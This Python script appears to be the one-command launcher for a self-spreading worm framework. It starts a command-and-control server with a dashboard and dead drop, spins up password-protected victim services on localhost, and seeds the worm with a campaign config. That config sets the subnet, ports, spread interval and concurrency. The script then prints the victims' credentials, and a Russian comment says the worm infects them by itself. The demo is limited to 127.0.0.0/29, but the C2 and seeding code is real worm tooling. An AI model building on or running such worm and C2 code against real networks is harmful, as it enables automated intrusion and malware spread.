#!/usr/bin/env python3
"""One-command demo: victims, C2 and a seed all on localhost.

    python3 worm.py demo --victims 4 --open
"""
import argparse
import secrets
import sys
import threading
import time
import webbrowser

from . import agent, c2, lab, seed


def main(argv=None):
    parser = argparse.ArgumentParser(description="local worm demo")
    parser.add_argument("--victims", type=int, default=4)
    parser.add_argument("--base-port", type=int, default=2400)
    parser.add_argument("--open", action="store_true")
    args = parser.parse_args(argv)

    root = f".cache/worm_demo/{int(time.time())}"
    secret = secrets.token_bytes(16)
    artifact = root + "/agent.bin"

    _state, server = c2.serve(secret, 0, artifact=artifact,
                              dead_drop=root + "/dd.json")
    port = server.server_address[1]
    threading.Thread(target=server.serve_forever, args=(0.2,), daemon=True).start()

    box = lab.Lab(args.victims, args.base_port, root + "/victims").start()
    cfg = seed.build_cfg(
        secret, agent.campaign_id(secret), [f"http://127.0.0.1:{port}"],
        ports=f"{args.base_port}-{args.base_port + args.victims - 1}",
        subnet="127.0.0.0/29", targets=",".join(box.hosts()),
        interval=8, spread_interval=300, concurrency=16)
    info = seed.launch(cfg, targets=",".join(box.hosts()),
                       subnet="127.0.0.0/29", once=True)

    print()
    print(f"dashboard  http://127.0.0.1:{port}")
    print(f"campaign   {cfg['id']}   secret {secret.hex()}")
    print(f"seed       pid {info['pid']} sha {info['sha'][:16]}")
    print("victims:")
    for victim_port, user, password in box.passwords():
        print(f"  {victim_port}  {user}:{password or '(empty)'}")
    print("\nчервь заражает их сам; Ctrl-C останавливает лабораторию")
    if args.open:
        webbrowser.open(f"http://127.0.0.1:{port}")
    try:
        while True:
            time.sleep(2)
    except KeyboardInterrupt:
        server.shutdown()
        box.close()
        print("\nstopped")
        return 0


if __name__ == "__main__":
    sys.exit(main())
